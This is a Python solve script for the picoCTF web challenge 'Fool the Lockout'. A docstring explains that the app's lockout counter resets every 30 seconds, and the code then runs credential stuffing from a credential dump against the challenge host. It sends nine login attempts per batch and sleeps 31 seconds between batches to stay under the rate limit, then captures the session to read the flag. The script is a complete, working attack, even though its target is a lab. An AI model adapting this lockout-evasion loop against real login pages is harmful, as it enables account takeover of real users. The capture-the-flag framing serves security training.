#!/usr/bin/env python3
"""
Fool the Lockout — CyLab Security Academy (picoCTF)
Category : Web Exploitation | Difficulty: Medium
Author   : 6876h9

Vulnerability:
    The Flask app enforces a rate limit of MAX_REQUESTS=10 failed attempts
    per EPOCH_DURATION=30 second window, backed by request.remote_addr.
    There is no X-Forwarded-For trust, so IP spoofing via headers is
    ineffective. However, because the epoch counter resets fully after 30
    seconds, sending fewer than 10 attempts per window and sleeping just
    past the epoch boundary allows unlimited credential stuffing with zero
    lockout risk.

Strategy:
    - BATCH_SIZE = 9  (stays under the 10-attempt threshold)
    - SLEEP       = 31 (just over EPOCH_DURATION=30, ensures epoch resets)
    - On HTTP 302 the server issued a redirect to /, meaning login succeeded.
      Capture the session cookie and fetch the homepage to extract the flag.
"""

import requests
import time
import re
import sys

TARGET     = "http://candy-mountain.picoctf.net:59732"
CREDS_FILE = "creds-dump.txt"
BATCH_SIZE = 9
SLEEP      = 31


def load_credentials(path: str) -> list[tuple[str, str]]:
    creds = []
    with open(path) as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            user, pw = line.split(";", 1)
            creds.append((user, pw))
    return creds


def fetch_flag(session: requests.Session) -> str | None:
    resp = session.get(TARGET)
    match = re.search(r"picoCTF\{[^}]+\}", resp.text)
    return match.group(0) if match else None


def main():
    creds = load_credentials(CREDS_FILE)
    print(f"[*] Loaded {len(creds)} credential pairs.")
    print(f"[*] Batch size: {BATCH_SIZE} | Sleep between batches: {SLEEP}s\n")

    batch = 0
    for i, (user, pw) in enumerate(creds, start=1):
        if batch == BATCH_SIZE:
            print(f"[*] Batch limit reached. Sleeping {SLEEP}s for epoch reset...\n")
            time.sleep(SLEEP)
            batch = 0

        r = requests.post(
            f"{TARGET}/login",
            data={"username": user, "password": pw},
            allow_redirects=False
        )
        batch += 1
        print(f"[{i:>3}/{len(creds)}] {user}:{pw}  ->  HTTP {r.status_code}")

        if r.status_code == 302:
            print(f"\n[+] Valid credentials found: {user}:{pw}")
            s = requests.Session()
            s.post(f"{TARGET}/login", data={"username": user, "password": pw})
            flag = fetch_flag(s)
            if flag:
                print(f"[+] Flag: {flag}")
            else:
                print("[-] Logged in but flag not found in response body.")
            sys.exit(0)

    print("\n[-] Exhausted all credential pairs. No valid login found.")
    sys.exit(1)


if __name__ == "__main__":
    main()
